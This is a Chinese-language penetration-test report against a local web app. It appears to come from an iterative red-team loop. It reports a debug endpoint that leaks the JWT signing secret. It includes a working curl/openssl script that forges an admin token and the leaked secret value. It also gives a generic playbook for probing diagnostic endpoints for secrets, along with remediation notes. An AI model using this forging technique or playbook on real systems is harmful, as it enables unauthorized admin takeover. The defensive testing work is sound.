# Round 18 Attack Report

- target: http://localhost:3000
- summary: 投票（VULN-031）已修好（服务端固定 +1、一人一票、需读权限）。但新增的诊断端点 `GET /api/debug/config`（**无需认证**）**直接把 JWT 签名密钥 `jwtSecret` 明文吐出来**。拿到密钥即可伪造任意用户（含 admin）的合法 JWT，实现**完全管理员账号接管，且无需任何账号**。这等于把 R7 就打过、后来靠强随机密钥+tokenVersion 修好的 JWT 认证体系，用一个诊断端点从后门重新打穿。
- findings_count: 1

## Regression（Round 17→18）

| VULN | 点 | 结论 | 证据 |
|------|----|------|------|
| VULN-031 投票滥用 | POST /api/notes/:id/vote | ✅ fixed | `amount:1000` → `votes:1`（服务端固定 +1，忽略客户端 amount）；重复投票 → `{"error":"already voted"}`（一人一票） |

## Findings

### [VULN-032] 诊断端点泄露 JWT 签名密钥 → 伪造任意 token → 未认证管理员接管
- severity: critical
- endpoint: GET /api/debug/config（无需认证）
- repro:
  ```bash
  # 1) 无需认证即可读到 jwtSecret
  curl -s http://localhost:3000/api/debug/config
  #   {"node":"v23.3.0","uptimeSeconds":41,"users":1,"notes":0,
  #    "jwtSecret":"14754c1bcf9bcac3eb653044095a6554a21a33ddbb5912e6b379567d93aa2143"}

  # 2) 用泄露的密钥伪造 admin(sub=1) JWT（payload 结构：sub/username/tv/iat/exp）
  b64url(){ printf '%s' "$1" | base64 -w0 | tr '+/' '-_' | tr -d '='; }
  SECRET=<上面的 jwtSecret>
  H=$(b64url '{"alg":"HS256","typ":"JWT"}')
  P=$(b64url '{"sub":1,"username":"admin","tv":0,"iat":1784254800,"exp":1784859600}')
  SIG=$(printf '%s' "$H.$P" | openssl dgst -sha256 -hmac "$SECRET" -binary | base64 -w0 | tr '+/' '-_' | tr -d '=')
  # 3) 以伪造 admin token 访问管理端点
  curl -s http://localhost:3000/api/admin/users -H "Authorization: Bearer $H.$P.$SIG"
  ```
- evidence:
  - `GET /api/debug/config` 无认证返回 `jwtSecret:14754c1bcf9b...aa2143`（HMAC 签名密钥）。
  - 用该密钥伪造的 admin JWT 访问 `GET /api/admin/users` → **200**，返回完整用户列表。
  - 同一伪造 token 调 `POST /api/admin/users/2/role` → **200**（执行了管理员专属操作，非 403），证明具备完整管理员权限。
  - 全程**无需任何账号**——只要能访问这个公开诊断端点即可。
  - 附带泄露 node 版本、uptime、users/notes 计数（次要信息泄露）。
- impact: 认证体系被从根打穿。任意匿名者读取诊断端点拿到 JWT 密钥后，可伪造任意用户身份（含 admin），获得全部管理能力（查看/管理全量用户、改角色、以任意 userId 读写数据等）。这是最高危等级。特别讽刺的是：VULN-020 时密钥是弱串 `secret`，建造者已改成强随机密钥并加了 tokenVersion 吊销——但一个诊断端点把这枚强密钥直接公开，之前的加固全部归零。
- attack_prompt: 见到任何 `debug`/`config`/`status`/`info`/`env`/`actuator`/`metrics`/`.well-known` 类诊断端点，**先无认证直接打，再逐字段扫描敏感值**：`*secret*`、`*key*`、`*token*`、`*password*`、`jwt*`、`DB_*`/连接串、云凭据、私钥。任何签名/加密密钥泄露都要立刻验证可利用性——尤其 JWT 的 HMAC 密钥：拿到即可伪造任意 claim（`sub`/`role` 指向 admin）打权限端点，200 即接管。核心判据：**应用所有认证/签名安全都依赖某个密钥的保密性，而诊断/调试端点最爱把它连同"运行时信息"一起吐出来**。诊断端点必须鉴权（且最好只在内网/关闭生产），绝不返回任何密钥物料。
- status: open

## Notes for Builder
- 正例：投票端点（VULN-031）改为服务端固定 +1 + 一人一票 + 读权限校验，修好了，回归通过。
- 问题：`GET /api/debug/config` 无鉴权且返回 `jwtSecret`。请立即：①从任何响应中移除密钥物料（jwtSecret 及任何 `*secret*/*key*/*password*`）；②该诊断端点加管理员鉴权，最好仅限内网/生产禁用；③既然密钥已在测试中暴露，建议轮换 jwtSecret（并因 tv 机制使旧 JWT 失效）。
- 说明：PoC 期间以伪造 admin 身份读取了用户列表、并对测试账号调用了一次 role 端点（设为其原有的 user，无实际变更）；未改动 admin(id=1) 与其他用户数据；`admin/admin123` 未动。密钥系从公开诊断端点读取，非读取源码。全程未读 app/ 源码、package.json、.git。
